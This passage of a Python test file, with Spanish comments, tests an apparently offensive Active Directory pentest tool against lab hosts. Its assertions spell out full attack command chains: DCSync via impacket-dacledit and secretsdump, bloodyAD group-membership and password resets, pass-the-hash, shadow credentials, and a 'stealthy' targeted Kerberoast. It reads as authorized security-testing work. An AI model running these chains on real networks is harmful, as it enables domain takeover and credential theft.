    assert classify(fake(name="telnet", port=23)) == "telnet"
    assert classify(fake(name="", port=23)) == "telnet"
    assert classify(fake(name="", port=9200)) == "elastic"
    assert classify(fake(name="", port=11211)) == "memcached"
    assert classify(fake(name="", port=2181)) == "zookeeper"
    assert classify(fake(name="zookeeper", port=38081)) == "zookeeper"
    assert classify(fake(name="", port=5984)) == "couchdb"
    assert classify(fake(name="", port=8009)) == "ajp"
    assert classify(fake(name="", port=1099)) == "rmi"
    assert classify(fake(name="", port=88)) == "kerberos"
    assert classify(fake(name="", port=2375)) == "docker" and classify(fake(name="", port=2376)) == "docker"
    assert classify(fake(name="", port=69)) == "tftp"
    assert classify(fake(name="", port=123)) == "ntp"
    # _all_findings: en --resume los findings vienen como listas (JSON) → deben normalizarse a
    # tupla y deduplicarse sin reventar (antes: TypeError al meter una lista en un set).
    assert _all_findings([], {}, [{"findings": [["alta", "x"], ["alta", "x"]]}], []) == [("alta", "x")]
    # #66: el resumen de exploits ordena por severidad antes de listar los 4 EDB-IDs de muestra, para
    # que incluyan el más grave y casen con 'peor:' (searchsploit los devuelve por EDB-ID, no gravedad).
    _vuln66 = [{"product": "X", "version": "1", "ports": [80], "service": "http", "term": "X",
                "known": False, "known_note": "",
                "exploits": [{"edb": "111", "sev": "media", "title": "a"},
                             {"edb": "222", "sev": "media", "title": "b"},
                             {"edb": "333", "sev": "media", "title": "c"},
                             {"edb": "444", "sev": "media", "title": "d"},
                             {"edb": "555", "sev": "critica", "title": "e"}]}]
    _f66 = [t for _s, t in _all_findings([], {}, [], _vuln66) if "exploit-db" in t][0]
    assert "peor: critica" in _f66 and "EDB-555" in _f66, _f66
    assert _mysql_ok(0, "1")
    assert not _mysql_ok(0, "ERROR 1045 (28000): Access denied for user 'root'@'host'")
    assert not _mysql_ok(1, "")
    assert _psql_ok(0, "1")
    assert not _psql_ok(2, 'psql: error: FATAL:  password authentication failed for user "postgres"')
    assert _snmp_ok("iso.3.6.1.2.1.1.1.0 = STRING: Linux kali 6.1.0")
    assert not _snmp_ok("Timeout: No Response from 10.10.10.10")
    assert _tomcat_ok(200, "<title>Tomcat</title> Web Application Manager — List Applications / Deploy")
    assert not _tomcat_ok(401, "")
    assert not _tomcat_ok(200, "<html>Index of /</html>")
    import base64 as _b64
    assert _b64.b64decode(_basic_auth_header("tomcat", "tomcat").split()[1]).decode() == "tomcat:tomcat"
    assert _is_tomcat(fake(product="Apache Tomcat/Coyote JSP engine", name="http"))
    assert not _is_tomcat(fake(product="nginx", name="http"))
    for _pr, _lst in DEFAULT_CREDS.items():
        for _it in _lst:
            assert len(_it) == 3, f"cred mal formada en {_pr}: {_it}"
    assert {"ftp", "ssh", "smb", "mysql", "postgres", "mssql", "snmp", "ipmi"} <= set(_CC_DISPATCH)
    # Enumeración de BBDD con credencial: parser de impacket-mssqlclient (la cabecera va pegada al
    # prompt en modo no-tty → se filtra; ERROR/guiones/estado fuera) + listas de BBDD de sistema.
    _mssql_out = ("\nSQL (WIN-HARD\\Fiona  guest@master)> name        \n---------   \n"
                  "master      \ntempdb      \nmodel       \nmsdb        \nTestingDB   \nTestAppDB   \n"
                  "SQL (WIN-HARD\\Fiona  guest@master)> \n")
    assert _parse_mssqlclient_col(_mssql_out) == ["master", "tempdb", "model", "msdb", "TestingDB", "TestAppDB"]
    assert _parse_mssqlclient_col('ERROR(X): Line 1: ... is not able to access the database "model"\n') == []
    assert "master" in _DB_SYSTEM["mssql"] and "information_schema" in _DB_SYSTEM["mysql"] and "template0" in _DB_SYSTEM["postgres"]
    # _pwn_clause: (Pwn3d!) = admin real solo en SMB/WinRM/WMI/MSSQL/LDAP; en RDP/VNC es solo acceso
    assert _pwn_clause("smb")[0] == "critica" and "ADMINISTRADOR" in _pwn_clause("smb")[1]
    assert _pwn_clause("mssql")[0] == "critica"
    assert _pwn_clause("rdp")[0] == "alta" and "NO admin" in _pwn_clause("rdp")[1]
    assert _pwn_clause("vnc")[0] == "alta"
    # Zerologon / GPP: substrings EXACTOS confirmados en el código fuente de nxc (no un ejemplo
    # de un blog) — "VULNERABLE" y "Attack failed..." no comparten texto, así que el check de
    # fp_smb (`"VULNERABLE" in out`) no da falsos positivos contra la frase de "parcheado".
    assert "VULNERABLE" in "VULNERABLE\nNext step: https://github.com/dirkjanm/CVE-2020-1472"
    assert "VULNERABLE" not in "Attack failed. Target is probably patched."
    assert "Found credentials in" in "Found \\\\dc\\\\SYSVOL\\\\x\\\\Groups.xml\nFound credentials in \\\\dc\\\\SYSVOL\\\\x\\\\Groups.xml\nPassword: x"
    assert "Found credentials in" not in "Searching SYSVOL share for potential XML files containing passwords"
    # _parse_laps_hits: formato real de nxc/modules/laps.py — 'User:' viene con el usuario
    # rellenado a 15 caracteres (de ahí el '\s+' del regex: puede haber varios espacios antes
    # de 'Password:', no uno solo). Varias líneas → varios equipos; sin 'Password:' no hay hit.
    # TEMA 6/Priority 1: ahora también devuelve el usuario (3-tupla), para poder reutilizar la
    # credencial — LAPSv1 (ms-Mcs-AdmPwd) nunca lo trae → se normaliza a 'Administrator'.
    assert _parse_laps_hits(
        "Getting LAPS Passwords\n"
        "Computer:WS01$ User:Administrator      Password:AbCdEf123!\n"
        "Computer:WS02$ User:Administrator      Password:GhIjKl456?\n"
    ) == [("WS01$", "Administrator", "AbCdEf123!"), ("WS02$", "Administrator", "GhIjKl456?")]
    assert _parse_laps_hits("Getting LAPS Passwords") == []
    assert _parse_laps_hits("") == []
    assert _parse_laps_hits("No result found with attribute ms-MCS-AdmPwd or msLAPS-Password !") == []

    # _parse_gmsa_hits: formato real de nxc/protocols/ldap.py — 'Account:<cuenta>  NTLM:<hash NT>'.
    # El hash NT (32 hex) se usa tal cual con pass-the-hash; tolera el prefijo LM opcional 'lm:nt'.
    assert _parse_gmsa_hits(
        "Getting GMSA Passwords\n"
        "Account: svc_sql$            NTLM: 31d6cfe0d16ae931b73c59d7e0c089c0\n"
        "Account: svc_web$            NTLM: aad3b435b51404eeaad3b435b51404ee:a1b2c3d4e5f60718293a4b5c6d7e8f90\n"
    ) == [("svc_sql$", "31d6cfe0d16ae931b73c59d7e0c089c0"),
          ("svc_web$", "a1b2c3d4e5f60718293a4b5c6d7e8f90")]
    assert _parse_gmsa_hits("Getting GMSA Passwords") == []
    assert _parse_gmsa_hits("") == []
    assert _parse_gmsa_hits("[-] No GMSA accounts found or no read permission") == []

    # ── Auditoría de ACLs abusables (mini-BloodHound) — parsers puros ──
    # _parse_daclread_rights: formato REAL de nxc -M daclread (ACE[i] info + '\tAccess mask : ...'),
    # con el prefijo 'LDAP ip 389 host' de nxc por delante. Solo marca derechos ABUSABLES.
    _dacl_ga = ("LDAP 172.16.7.3 389 DC01 Be careful, this module cannot read the DACLS recursively.\n"
                "LDAP 172.16.7.3 389 DC01 ACE[14] info\n"
                "LDAP 172.16.7.3 389 DC01 \tAccess mask               : GenericAll (0x10000000)\n"
                "LDAP 172.16.7.3 389 DC01 \tTrustee (SID)             : INLANEFREIGHT\\CT059 (S-1-5-21-1-2-3-1130)")
    assert _parse_daclread_rights(_dacl_ga) == ["GenericAll"]
    assert _daclread_has_ace(_dacl_ga) and not _daclread_has_ace("LDAP ... [-] nada")
    _dacl_wd = ("LDAP x 389 DC ACE[2] info\n"
                "LDAP x 389 DC \tAccess mask               : WriteDACL, WriteOwner, ReadControl (0xc0000)\n"
                "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-..-1130)")
    assert _parse_daclread_rights(_dacl_wd) == ["WriteDACL", "WriteOwner"]   # ReadControl NO es abusable
    # derechos de solo lectura normales → nada que flaggear (no falso positivo)
    assert _parse_daclread_rights("LDAP x 389 DC \tAccess mask : ReadProperties, ListChildObjects (0x14)") == []

    # AllExtendedRights (TEMA 7, daclread): bit 0x100 (ADS_RIGHT_DS_CONTROL_ACCESS). En una ACE
    # ESTÁNDAR nxc lo imprime literal por su nombre (parse_perms, enum ACCESS_MASK genérico).
    _dacl_aer_std = ("LDAP x 389 DC ACE[0] info\n"
                     "LDAP x 389 DC \tAccess mask               : GenericRead, AllExtendedRights (0x80000100)\n"
                     "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-..-1130)")
    assert _parse_daclread_rights(_dacl_aer_std) == ["AllExtendedRights"]
    # En una ACE OBJETO-ESPECÍFICA el MISMO bit se imprime como 'ControlAccess'
    # (ALLOWED_OBJECT_ACE_MASK_FLAGS) — SIN GUID concreto ('Object type (GUID)' ausente, porque
    # ObjectTypeLen==0) significa "TODOS los extended rights", no uno específico: cuenta igual.
    _dacl_ctl_noguid = ("LDAP x 389 DC ACE[9] info\n"
                        "LDAP x 389 DC \tAccess mask               : ControlAccess\n"
                        "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-..-1130)")
    assert _parse_daclread_rights(_dacl_ctl_noguid) == ["AllExtendedRights"]
    # CON un GUID concreto (DS-Replication-Get-Changes-All, WriteMembers, ResetPassword…) es un
    # right MÁS ESPECÍFICO, no "todos" — NO debe marcarse como AllExtendedRights (ya lo cubre el
    # check RIGHTS=DCSync/RIGHTS=WriteMembers/RIGHTS=ResetPassword dedicado, con su propio GUID).
    _dacl_ctl_guid = ("LDAP x 389 DC ACE[0] info\n"
                      "LDAP x 389 DC \tAccess mask               : ControlAccess\n"
                      "LDAP x 389 DC \tObject type (GUID)        : DS-Replication-Get-Changes-All (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)\n"
                      "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-..-1130)")
    assert _parse_daclread_rights(_dacl_ctl_guid) == []

    # _acl_abuse_cmds: comando bloodyAD correcto según el derecho (contra IP, NTLM, '-p :hash' si PtH)
    _ga_cmds = _acl_abuse_cmds(["GenericAll"], "Domain Admins", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3")
    assert len(_ga_cmds) == 1 and "bloodyAD --host 172.16.7.3 -d inlanefreight.local" in _ga_cmds[0]
    assert "add groupMember 'Domain Admins' CT059" in _ga_cmds[0] and "net rpc" not in _ga_cmds[0]
    _wd_cmds = _acl_abuse_cmds(["WriteDACL"], "Domain Admins", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3")
    assert len(_wd_cmds) == 2 and "add genericAll" in _wd_cmds[0] and "add groupMember" in _wd_cmds[1]   # 2 pasos
    _wo_cmds = _acl_abuse_cmds(["WriteOwner"], "Domain Admins", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3")
    assert len(_wo_cmds) == 3 and "set owner" in _wo_cmds[0]   # owner → genericAll → addmem
    _h_cmds = _acl_abuse_cmds(["GenericAll"], "Domain Admins", "CT059", "ignored", True, "inlanefreight.local", "172.16.7.3")
    assert "-p :ignored" in _h_cmds[0]   # PtH: bloodyAD -p :hash, en claro por defecto
    globals()["SHOW_SECRETS"] = False
    try:
        assert "-p ':***'" in _acl_abuse_cmds(["GenericAll"], "Domain Admins", "CT059", "ignored", True,
                                              "inlanefreight.local", "172.16.7.3")[0]   # --hide-secrets: enmascarado
    finally:
        globals()["SHOW_SECRETS"] = True

    # _acl_abuse_cmds con kind="account": el objetivo es una CUENTA (p. ej. 'Administrator'),
    # no un grupo → el paso final es 'set password', NUNCA 'add groupMember' — caso real: el
    # operador detectó el control sobre un grupo pero el camino que de verdad siguió fue
    # resetearle la contraseña a la cuenta 'Administrator' directamente.
    _acc_ga = _acl_abuse_cmds(["GenericAll"], "Administrator", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3", kind="account")
    assert len(_acc_ga) == 1 and "set password Administrator 'NuevaPass123!'" in _acc_ga[0]
    assert "add groupMember" not in _acc_ga[0]
    _acc_wd = _acl_abuse_cmds(["WriteDACL"], "Administrator", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3", kind="account")
    assert len(_acc_wd) == 2 and "add genericAll" in _acc_wd[0] and "set password" in _acc_wd[1]
    assert "# 1)" in _acc_wd[0] and "# 2)" in _acc_wd[1]
    _acc_wo = _acl_abuse_cmds(["WriteOwner"], "Administrator", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3", kind="account")
    assert len(_acc_wo) == 3 and "set owner" in _acc_wo[0] and "set password" in _acc_wo[2]
    assert "# 1)" in _acc_wo[0] and "# 2)" in _acc_wo[1] and "# 3)" in _acc_wo[2]
    # kind="group" (por defecto, sin pasarlo) sigue dando EXACTAMENTE el texto de siempre —
    # no se rompe nada para los llamantes existentes.
    assert _acl_abuse_cmds(["GenericAll"], "Domain Admins", "CT059", "charlie1", False, "inlanefreight.local", "172.16.7.3") == _ga_cmds

    # _surface_acl_abuse (cableo): DCSync sobre el dominio + GenericAll sobre Domain Admins →
    # DOS críticas + los comandos de abuso (secretsdump / bloodyAD). Caso real: CT059.
    _real_rcr_acl = _run_capture_retry

    def _fake_daclread(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "RIGHTS=DCSync" in s:
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask               : ControlAccess\n"
                       "LDAP x 389 DC \tObject type (GUID)        : DS-Replication-Get-Changes-All (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        if "TARGET=Domain Admins" in s:
            return 0, ("LDAP x 389 DC ACE[5] info\nLDAP x 389 DC \tAccess mask               : GenericAll (0x10000000)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        # token EXACTO de la lista (no substring de 'TARGET=Administrators', el grupo plural, que
        # SÍ contendría 'TARGET=Administrator' si se mirara como substring de 's' — de ahí 'in cmd').
        if "TARGET=Administrator" in cmd:
            return 0, ("LDAP x 389 DC ACE[7] info\nLDAP x 389 DC \tAccess mask               : WriteDACL (0x40000)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE para este principal"   # Enterprise Admins / Administrators (grupo)
    globals()["_run_capture_retry"] = _fake_daclread
    _acl_res = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_res, "FAKE_NXC", "172.16.7.3", "CT059", "charlie1", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-p", "/tmp/x.pw"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl
    _acl_crit = [t for s, t in _acl_res["findings"] if s == "critica"]
    assert any("DCSync viable" in t and "CT059" in t for t in _acl_crit), _acl_crit
    assert any("GenericAll" in t and "Domain Admins" in t and "escalada DIRECTA" in t for t in _acl_crit), _acl_crit
    # la CUENTA 'Administrator' (no un grupo): WriteDACL → hallazgo propio + comando 'set password',
    # nunca 'add groupMember' — esto es justo lo que antes NO se detectaba (solo miraba grupos).
    assert any("Administrator" in t and "WriteDACL" in t and "resetear su contraseña" in t for t in _acl_crit), _acl_crit
    _acl_next = " ".join(_acl_res["next"])
    assert "impacket-secretsdump -just-dc inlanefreight.local/CT059" in _acl_next
    assert "bloodyAD --host 172.16.7.3 -d inlanefreight.local" in _acl_next
    assert "add groupMember 'Domain Admins' CT059" in _acl_next and "net rpc" not in _acl_next
    assert "set password Administrator 'NuevaPass123!'" in _acl_next   # cadena de abuso de la cuenta, 2 pasos (WriteDACL)

    # _surface_acl_abuse + AllExtendedRights (TEMA 7): SIN el GUID DS-Replication-Get-Changes-All
    # (la 1ª pasada RIGHTS=DCSync no ve nada), pero con ControlAccess SIN GUID concreto sobre el
    # dominio raíz (2ª pasada, sin filtro) — AllExtendedRights incluye DS-Replication-Get-Changes-
    # All, así que DCSync debe darse por viable IGUAL que con GenericAll/WriteDACL (antes solo esos
    # 4 derechos activaban el "DCSync implícito"; AllExtendedRights se perdía).
    def _fake_daclread_aer(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "RIGHTS=DCSync" in s:
            return 0, "LDAP x 389 DC [*] sin ACE para este principal"
        if "TARGET_DN=dc=inlanefreight,dc=local" in s and "PRINCIPAL=CT059" in s:
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask               : ControlAccess\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE para este principal"
    globals()["_run_capture_retry"] = _fake_daclread_aer
    _acl_aer_res = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_aer_res, "FAKE_NXC", "172.16.7.3", "CT059", "charlie1", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-p", "/tmp/x.pw"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl
    _acl_aer_crit = [t for s, t in _acl_aer_res["findings"] if s == "critica"]
    assert any("DCSync viable" in t and "CT059" in t for t in _acl_aer_crit), _acl_aer_crit
    assert any("impacket-secretsdump -just-dc" in n for n in _acl_aer_res["next"]), _acl_aer_res["next"]

    # ── Slice acl-audit (bugs encontrados a mano, workflow failed) ─────────────────────────────
    # BUG: _parse_daclread_rights reconoce 'WriteProperty' singular (ALLOWED_OBJECT_ACE_MASK_FLAGS
    # de nxc) además del plural 'WriteProperties' (SIMPLE_PERMISSIONS/ACCESS_MASK). Un principal con
    # SOLO WriteMembers sobre 'Domain Admins' se imprime como 'Access mask : WriteProperty'
    # (right OBJETO-ESPECÍFICO con GUID del atributo 'member') y palantir lo perdía.
    _dacl_wp_sing = ("LDAP x 389 DC ACE[3] info\n"
                     "LDAP x 389 DC \tAccess mask               : WriteProperty\n"
                     "LDAP x 389 DC \tObject type (GUID)        : Member (bf9679c0-0de6-11d0-a285-00aa003049e2)")
    assert "WriteProperty" in _parse_daclread_rights(_dacl_wp_sing), _parse_daclread_rights(_dacl_wp_sing)

    # BUG: impacket-secretsdump del hallazgo DCSync usa el formato correcto en pass-the-hash.
    # Antes siempre decía 'user:***@ip', inválido con -H. Hash → '-hashes :<hash>' + 'user@ip'.
    _real_rcr_acl2 = _run_capture_retry

    def _fake_daclread_dcsync_hash(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "RIGHTS=DCSync" in s:
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask : ControlAccess\n"
                       "LDAP x 389 DC \tObject type (GUID) : DS-Replication-Get-Changes-All (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)\n"
                       "LDAP x 389 DC \tTrustee (SID) : DOM\\CT059 (S-1-5-21-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE"
    globals()["_run_capture_retry"] = _fake_daclread_dcsync_hash
    _acl_h = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_h, "FAKE_NXC", "172.16.7.3", "CT059", "aad3...:abcd1234", True,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-H", "aad3...:abcd1234"], "-u CT059 -H '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl2
    _acl_h_next = " ".join(_acl_h["next"])
    assert "-hashes :aad3...:abcd1234" in _acl_h_next, _acl_h_next   # en claro por defecto
    assert "CT059@172.16.7.3" in _acl_h_next, _acl_h_next
    assert "CT059:aad3...:abcd1234@172.16.7.3" not in _acl_h_next, _acl_h_next   # formato viejo (incorrecto con hash) ya no sale

    # Shadow Credentials: GenericAll DIRECTO (no WriteDACL-con-2-pasos) sobre una cuenta de alto
    # valor sugiere 'certipy shadow auto' ADEMÁS de 'set password' — la vía real cuando esa cuenta
    # es una gMSA/equipo o exige smart card (ahí un reset de contraseña normal no vale). Con solo
    # WriteDACL (fixture de arriba, _acl_res) NO debe aparecer: ahí aún no hay GenericAll directo.
    def _fake_daclread_shadow(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "TARGET=Administrator" in cmd and "RIGHTS=ResetPassword" not in s:
            return 0, ("LDAP x 389 DC ACE[2] info\nLDAP x 389 DC \tAccess mask               : GenericAll (0x10000000)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE para este principal"
    globals()["_run_capture_retry"] = _fake_daclread_shadow
    _acl_sh = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_sh, "FAKE_NXC", "172.16.7.3", "CT059", "charlie1", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-p", "/tmp/x.pw"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl2
    _acl_sh_next = " ".join(_acl_sh["next"])
    assert "certipy shadow auto -u CT059@inlanefreight.local -p charlie1 -account Administrator -dc-ip 172.16.7.3" in _acl_sh_next, _acl_sh_next
    assert "gMSA/cuenta de equipo o exige smart card" in _acl_sh_next, _acl_sh_next
    assert not any("certipy shadow auto" in n for n in _acl_res["next"]), _acl_res["next"]   # WriteDACL-only: no aplica
    # AD#6: Kerberoast DIRIGIDO como alternativa SIGILOSA a 'set password' cuando hay GenericWrite/
    # GenericAll sobre la cuenta (aquí GenericAll directo). 4 pasos: planta SPN → GetUserSPNs
    # -request-user → hashcat 13100 → LIMPIEZA (quita el SPN). No le toca la contraseña → el dueño
    # no se entera. Mismo gating que Shadow Creds: con WriteDACL-only (_acl_res) NO debe aparecer.
    assert "Kerberoast dirigido (SIGILOSO" in _acl_sh_next, _acl_sh_next
    assert "set object Administrator servicePrincipalName -v HTTP/kerb.inlanefreight.local" in _acl_sh_next, _acl_sh_next
    assert "-request-user Administrator -dc-ip 172.16.7.3 -outputfile tgs_Administrator.hash" in _acl_sh_next, _acl_sh_next
    assert "hashcat -m 13100 tgs_Administrator.hash" in _acl_sh_next, _acl_sh_next
    assert "servicePrincipalName   # 4) LIMPIEZA" in _acl_sh_next, _acl_sh_next   # el SPN se quita al final
    assert not any("Kerberoast dirigido" in n for n in _acl_res["next"]), _acl_res["next"]   # WriteDACL-only: no aplica

    # P2 (operator-asked, visto en vivo HTB Forest): técnica de 2 saltos "WriteDacl heredado →
    # auto-concesión de DCSync" — controlas un grupo NO de alto valor ('Exchange Windows
    # Permissions', ver _ACL_WRITEDACL_GROUPS) y ESE grupo tiene WriteDacl sobre el dominio →
    # cadena completa de comandos (unirte al grupo, verificar member, dacledit write DCSync,
    # secretsdump). El check de grupos HV (arriba) NO ve esta ruta: el grupo intermedio no es
    # Domain Admins/Enterprise Admins/Administrators.
    _real_rcr_acl6 = _run_capture_retry

    def _fake_daclread_chain(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "TARGET=Exchange Windows Permissions" in cmd and "PRINCIPAL=CT059" in cmd:
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask               : GenericAll (0x10000000)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        if "TARGET_DN=dc=inlanefreight,dc=local" in s and "PRINCIPAL=Exchange Windows Permissions" in cmd:
            return 0, ("LDAP x 389 DC ACE[1] info\nLDAP x 389 DC \tAccess mask               : WriteDACL (0x40000)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\Exchange Windows Permissions (S-1-5-21-1-2-3-1125)")
        return 0, "LDAP x 389 DC [*] sin ACE para este principal"
    globals()["_run_capture_retry"] = _fake_daclread_chain
    _acl_chain = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_chain, "FAKE_NXC", "172.16.7.3", "CT059", "charlie1", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-p", "/tmp/x.pw"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl6
    _chain_crit = [t for s, t in _acl_chain["findings"] if s == "critica"]
    assert any("Exchange Windows Permissions" in t and "ruta de 2 saltos a DCSync" in t for t in _chain_crit), _chain_crit
    _chain_next = " ".join(_acl_chain["next"])
    assert "bloodyAD --host 172.16.7.3 -d inlanefreight.local -u CT059 -p charlie1 add groupMember 'Exchange Windows Permissions' CT059" in _chain_next, _chain_next
    assert "net rpc group addmem 'Exchange Windows Permissions' CT059 -U inlanefreight.local/CT059%charlie1 -S 172.16.7.3" in _chain_next, _chain_next
    assert "nxc ldap 172.16.7.3 -u CT059 -p charlie1 --groups 'Exchange Windows Permissions'" in _chain_next, _chain_next
    assert "impacket-dacledit -action write -rights DCSync -principal CT059 -target-dn dc=inlanefreight,dc=local inlanefreight.local/CT059:charlie1" in _chain_next, _chain_next
    assert "impacket-secretsdump -just-dc inlanefreight.local/CT059:charlie1@172.16.7.3" in _chain_next, _chain_next
    assert "ERROR_DS_DRA_BAD_DN" in _chain_next and "Zerologon" in _chain_next
    assert "INSUFF_ACCESS" in _chain_next and "ntpdate" in _chain_next and "/etc/hosts" in _chain_next

    # Pass-the-hash en la cadena: 'net rpc' (solo soporta contraseña en claro) NO debe ofrecerse
    # con -H; dacledit/secretsdump SÍ en formato hash ('-hashes :HASH').
    _real_rcr_acl6h = _run_capture_retry
    globals()["_run_capture_retry"] = _fake_daclread_chain
    _acl_chain_h = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_chain_h, "FAKE_NXC", "172.16.7.3", "CT059", "aad3...:abcd1234", True,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-H", "aad3...:abcd1234"], "-u CT059 -H '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl6h
    _chain_h_next = " ".join(_acl_chain_h["next"])
    assert "net rpc group addmem" not in _chain_h_next, _chain_h_next   # no vale con hash
    assert "-hashes :aad3...:abcd1234 inlanefreight.local/CT059" in _chain_h_next, _chain_h_next
    assert "CT059@172.16.7.3" in _chain_h_next, _chain_h_next   # secretsdump en forma hash

    # Si ya hay DCSync viable por otra vía (derecho directo sobre el dominio), la cadena de 2
    # saltos NO debe repetirse — sería un hallazgo redundante para el mismo objetivo final.
    def _fake_daclread_dcsync_direct(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "RIGHTS=DCSync" in s:
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask               : ControlAccess\n"
                       "LDAP x 389 DC \tObject type (GUID)        : DS-Replication-Get-Changes-All (1131f6ad-9c07-11d1-f79f-00c04fc2dcd2)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        if "TARGET=Exchange Windows Permissions" in cmd and "PRINCIPAL=CT059" in cmd:
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask               : GenericAll (0x10000000)\n"
                       "LDAP x 389 DC \tTrustee (SID)             : DOM\\CT059 (S-1-5-21-1-2-3-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE para este principal"
    _real_rcr_acl6d = _run_capture_retry
    globals()["_run_capture_retry"] = _fake_daclread_dcsync_direct
    _acl_chain_skip = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_chain_skip, "FAKE_NXC", "172.16.7.3", "CT059", "charlie1", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059", "-p", "/tmp/x.pw"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl6d
    assert not any("ruta de 2 saltos a DCSync" in t for s, t in _acl_chain_skip["findings"]), _acl_chain_skip["findings"]

    # BUG: GenericAll sobre el DOMINIO raíz (sin ACE con GUID DCSync) también implica DCSync — la
    # primera pasada con RIGHTS=DCSync no lo detecta (filtra por GUID), la 2a sin filtro sí. Caso real.
    _real_rcr_acl3 = _run_capture_retry

    def _fake_daclread_domain_ga(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "TARGET_DN=dc=inlanefreight,dc=local" in s and "RIGHTS=DCSync" not in s:
            # ACE normal (NO objeto-específico): GenericAll sobre el dominio → DCSync implícito
            return 0, ("LDAP x 389 DC ACE[0] info\nLDAP x 389 DC \tAccess mask : GenericAll\n"
                       "LDAP x 389 DC \tTrustee (SID) : DOM\\CT059 (S-1-5-21-1130)")
        return 0, "LDAP x 389 DC [*] sin ACE"   # el filtro DCSync (específico del GUID) NO casa
    globals()["_run_capture_retry"] = _fake_daclread_domain_ga
    _acl_d = _fp("reuse-ldap", "x", [389])
    try:
        _surface_acl_abuse(_acl_d, "FAKE_NXC", "172.16.7.3", "CT059", "p", False,
                           "inlanefreight.local", "dc=inlanefreight,dc=local",
                           ["-u", "CT059"], "-u CT059 -p '***'", set())
    finally:
        globals()["_run_capture_retry"] = _real_rcr_acl3
    assert any("DCSync viable" in t for s, t in _acl_d["findings"] if s == "critica"), _acl_d["findings"]

    # BUG: WriteMembers aislado sobre Domain Admins (right GUID-específico sin GenericAll) también
    # se detecta — la pasada normal no lo pilla (ACE objeto-específico con nombres singulares), la 2a
    # pasada con RIGHTS=WriteMembers sí. nxc confirmado en nxc/modules/daclread.py:234.
    _real_rcr_acl4 = _run_capture_retry

    def _fake_daclread_wm(cmd, timeout=None, quiet=False, **kw):
        s = " ".join(cmd)
        if "TARGET=Domain Admins" in s and "RIGHTS=WriteMembers" in s:
            return 0, ("LDAP x 389 DC ACE[1] info\nLDAP x 389 DC \tAccess mask : WriteProperty\n"
                       "LDAP x 389 DC \tObject type (GUID) : Member (bf9679c0-...)\n"
